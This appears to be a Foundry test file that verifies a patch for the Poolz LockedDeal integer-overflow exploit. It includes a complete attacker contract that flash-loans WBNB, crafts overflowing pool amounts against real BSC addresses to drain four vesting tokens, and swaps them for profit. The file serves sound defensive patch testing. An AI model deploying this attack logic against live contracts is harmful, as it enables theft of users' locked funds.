// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch verification for the Poolz LockedDeal (Mar 2023) getArraySum overflow.
//
// The fix (patch/fix.diff): getArraySum() adds with SafeMath.add instead of a raw `+`
// (and CreatePoolsWrtTime multiplies that sum with SafeMath.mul), so a crafted amount
// array can no longer wrap the deposit total down to 1 wei. The patched runtime in
// patch/runtime/<address>.hex is the patched source (patch/src/LockedDeal.sol) compiled
// with the on-chain contract's exact compiler settings; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2023-03-poolz_exp --match-path test/poolz_patch.sol -vv

interface IDPPFlash {
    function flashLoan(uint256 baseAmount, uint256 quoteAmount, address assetTo, bytes memory data) external;
}

interface ILockedDeal {
    function CreateMassPools(
        address _Token,
        uint64[] memory _FinishTime,
        uint256[] memory _StartAmount,
        address[] memory _Owner
    ) external returns (uint256, uint256);

    function CreatePoolsWrtTime(
        address _Token,
        uint64[] memory _FinishTime,
        uint256[] memory _StartAmount,
        address[] memory _Owner
    ) external returns (uint256, uint256);

    function WithdrawToken(uint256 _PoolId) external returns (bool);

    function GetPoolData(uint256 _id) external view returns (uint64, uint256, address, address);
}

IDPPFlash constant DPP = IDPPFlash(0x6098A5638d8D7e9Ed2f952d35B2b67c34EC6B476);
WBNB constant WBNB_ = WBNB(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
IERC20 constant MNZ = IERC20(0x861f1E1397daD68289e8f6a09a2ebb567f1B895C);
IERC20 constant WOD = IERC20(0x298632D8EA20d321fAB1C9B473df5dBDA249B2b6);
IERC20 constant SIP = IERC20(0x9e5965d28E8D44CAE8F9b809396E0931F9Df71CA);
IERC20 constant ECIO = IERC20(0x327A3e880bF2674Ee40b6f872be2050Ed406b021);
IERC20 constant BUSD = IERC20(0xe9e7CEA3DedcA5984780Bafc599bD69ADd087D56);
IPancakeRouter constant ROUTER = IPancakeRouter(payable(0x10ED43C718714eb63d5aA57B78B54704E256024E));
ILockedDeal constant LOCKED_DEAL = ILockedDeal(0x8BfAA473a899439d8E07BF86a8C6cE5De42fE54B);

/// The DeFiHackLabs attack from test/poolz_exp.sol, moved into its own contract so it can
/// run against both versions: flash-loan 1 WBNB, then for MNZ, SIP, WOD and ECIO buy a seed,
/// CreateMassPools([type(uint256).max - bal + 2, bal]) (sum wraps to 1 wei), WithdrawToken
/// on the inflated pool, sell; repay the loan.
contract PoolzAttacker {
    function run() external {
        DPP.flashLoan(1e18, 0, address(this), "poolz");
    }

    function DPPFlashLoanCall(address, uint256, uint256, bytes memory) external {
        IERC20[4] memory tokens = [MNZ, SIP, WOD, ECIO];
        for (uint256 i = 0; i < 4; i++) {
            tokens[i].approve(address(LOCKED_DEAL), type(uint256).max);
            tokens[i].approve(address(ROUTER), type(uint256).max);
        }
        for (uint256 i = 0; i < 4; i++) {
            IERC20 token = tokens[i];
            WBNB_.withdraw(1e18);
            ROUTER.swapExactETHForTokens{value: 1 ether}(1, _path(token, true), address(this), block.timestamp);
            _drain(token);
            ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(
                token.balanceOf(address(this)), 0, _path(token, false), address(this), block.timestamp
            );
        }
        WBNB_.transfer(address(DPP), 1e18);
    }

    function _drain(IERC20 token) internal {
        uint256 bal = token.balanceOf(address(LOCKED_DEAL));
        uint64[] memory t = new uint64[](2);
        t[0] = uint64(block.timestamp);
        t[1] = uint64(block.timestamp);
        uint256[] memory amounts = new uint256[](2);
        amounts[0] = type(uint256).max - bal + 2;
        amounts[1] = bal;
        address[] memory owners = new address[](2);
        owners[0] = address(this);
        owners[1] = address(this);
        (, uint256 lastPoolId) = LOCKED_DEAL.CreateMassPools(address(token), t, amounts, owners);
        LOCKED_DEAL.WithdrawToken(lastPoolId);
    }

    // Same routes as the original PoC: WOD trades directly against WBNB, the others via BUSD.
    function _path(IERC20 token, bool buy) internal pure returns (address[] memory path) {
        if (address(token) == address(WOD)) {
            path = new address[](2);
            path[0] = buy ? address(WBNB_) : address(token);
            path[1] = buy ? address(token) : address(WBNB_);
        } else {
            path = new address[](3);
            path[0] = buy ? address(WBNB_) : address(token);
            path[1] = address(BUSD);
            path[2] = buy ? address(token) : address(WBNB_);
        }
    }

    receive() external payable {}
}

contract PoolzPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x8bfaa473a899439d8e07bf86a8c6ce5de42fe54b.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 26_475_403);
        vm.label(address(LOCKED_DEAL), "LockedDeal");
    }

    function _applyPatch() internal {
        vm.etch(address(LOCKED_DEAL), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _vaultBalances() internal view returns (uint256[4] memory b) {
        b[0] = MNZ.balanceOf(address(LOCKED_DEAL));
        b[1] = SIP.balanceOf(address(LOCKED_DEAL));
        b[2] = WOD.balanceOf(address(LOCKED_DEAL));
        b[3] = ECIO.balanceOf(address(LOCKED_DEAL));
    }

    /// Control: the unpatched LockedDeal is drained of all four vesting tokens.
    function test_vulnerable_exploitDrainsVestingTokens() public {
        uint256[4] memory before = _vaultBalances();
        PoolzAttacker attacker = new PoolzAttacker();
        attacker.run();
        uint256[4] memory afterB = _vaultBalances();
        emit log_named_decimal_uint("vulnerable: LockedDeal MNZ before", before[0], 18);
        emit log_named_decimal_uint("vulnerable: LockedDeal MNZ after", afterB[0], 18);
        emit log_named_decimal_uint("vulnerable: attacker WBNB profit", WBNB_.balanceOf(address(attacker)), 18);
        for (uint256 i = 0; i < 4; i++) {
            assertGt(before[i], 1e18, "vault held vesting tokens");
            assertEq(afterB[i], 1, "vault drained to 1 wei");
        }
        assertGt(WBNB_.balanceOf(address(attacker)), 50 ether, "attacker profits");
    }

    /// The patched contract: the same attack reverts on the first CreateMassPools and nothing moves.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256[4] memory before = _vaultBalances();
        PoolzAttacker attacker = new PoolzAttacker();
        vm.expectRevert(bytes("SafeMath: addition overflow"));
        attacker.run();
        uint256[4] memory afterB = _vaultBalances();
        emit log_named_decimal_uint("patched: LockedDeal MNZ before", before[0], 18);
        emit log_named_decimal_uint("patched: LockedDeal MNZ after", afterB[0], 18);
        for (uint256 i = 0; i < 4; i++) {
            assertEq(afterB[i], before[i], "vesting balance untouched");
        }
        assertEq(WBNB_.balanceOf(address(attacker)), 0, "attacker gains nothing");
        assertEq(MNZ.balanceOf(address(attacker)), 0, "attacker holds no MNZ");
    }

    /// The patch keeps bulk pool creation working: an honest CreateMassPools pulls exactly the sum,
    /// credits each pool, and an unlocked pool pays its owner while a locked one stays put.
    function test_patched_createMassPoolsStillWorks() public {
        _applyPatch();
        address alice = makeAddr("alice");
        address bob = makeAddr("bob");
        address carol = makeAddr("carol");
        deal(address(MNZ), alice, 1_000e18);
        uint256 vaultBefore = MNZ.balanceOf(address(LOCKED_DEAL));

        uint64[] memory t = new uint64[](2);
        t[0] = uint64(block.timestamp);
        t[1] = uint64(block.timestamp + 30 days);
        uint256[] memory amounts = new uint256[](2);
        amounts[0] = 100e18;
        amounts[1] = 200e18;
        address[] memory owners = new address[](2);
        owners[0] = bob;
        owners[1] = carol;

        vm.startPrank(alice);
        MNZ.approve(address(LOCKED_DEAL), type(uint256).max);
        (uint256 first, uint256 last) = LOCKED_DEAL.CreateMassPools(address(MNZ), t, amounts, owners);
        vm.stopPrank();

        assertEq(last, first + 1, "two pools created");
        assertEq(MNZ.balanceOf(alice), 700e18, "alice paid exactly 300 MNZ");
        assertEq(MNZ.balanceOf(address(LOCKED_DEAL)), vaultBefore + 300e18, "vault received 300 MNZ");

        assertTrue(LOCKED_DEAL.WithdrawToken(first), "unlocked pool withdraws");
        assertEq(MNZ.balanceOf(bob), 100e18, "bob gets his 100 MNZ");
        assertFalse(LOCKED_DEAL.WithdrawToken(last), "locked pool stays locked");
        assertEq(MNZ.balanceOf(carol), 0);

        vm.prank(carol);
        (uint64 unlock, uint256 amount, address owner, address token) = LOCKED_DEAL.GetPoolData(last);
        assertEq(unlock, t[1]);
        assertEq(amount, 200e18);
        assertEq(owner, carol);
        assertEq(token, address(MNZ));
    }

    /// CreatePoolsWrtTime (the other caller of getArraySum) still pulls sum * finishTimes,
    /// and an amount whose product would wrap now reverts instead of under-collecting.
    function test_patched_createPoolsWrtTimeChecked() public {
        _applyPatch();
        address alice = makeAddr("alice");
        deal(address(MNZ), alice, 1_000e18);
        uint256 vaultBefore = MNZ.balanceOf(address(LOCKED_DEAL));

        uint64[] memory t = new uint64[](2);
        t[0] = uint64(block.timestamp + 1 days);
        t[1] = uint64(block.timestamp + 2 days);
        uint256[] memory amounts = new uint256[](1);
        amounts[0] = 50e18;
        address[] memory owners = new address[](1);
        owners[0] = alice;

        vm.startPrank(alice);
        MNZ.approve(address(LOCKED_DEAL), type(uint256).max);
        LOCKED_DEAL.CreatePoolsWrtTime(address(MNZ), t, amounts, owners);
        assertEq(MNZ.balanceOf(address(LOCKED_DEAL)), vaultBefore + 100e18, "pulled 50 MNZ x 2 finish times");

        amounts[0] = 2 ** 255 + 1; // (2^255 + 1) * 2 wraps to 2 on the unpatched code
        vm.expectRevert(bytes("SafeMath: multiplication overflow"));
        LOCKED_DEAL.CreatePoolsWrtTime(address(MNZ), t, amounts, owners);
        vm.stopPrank();
    }
}
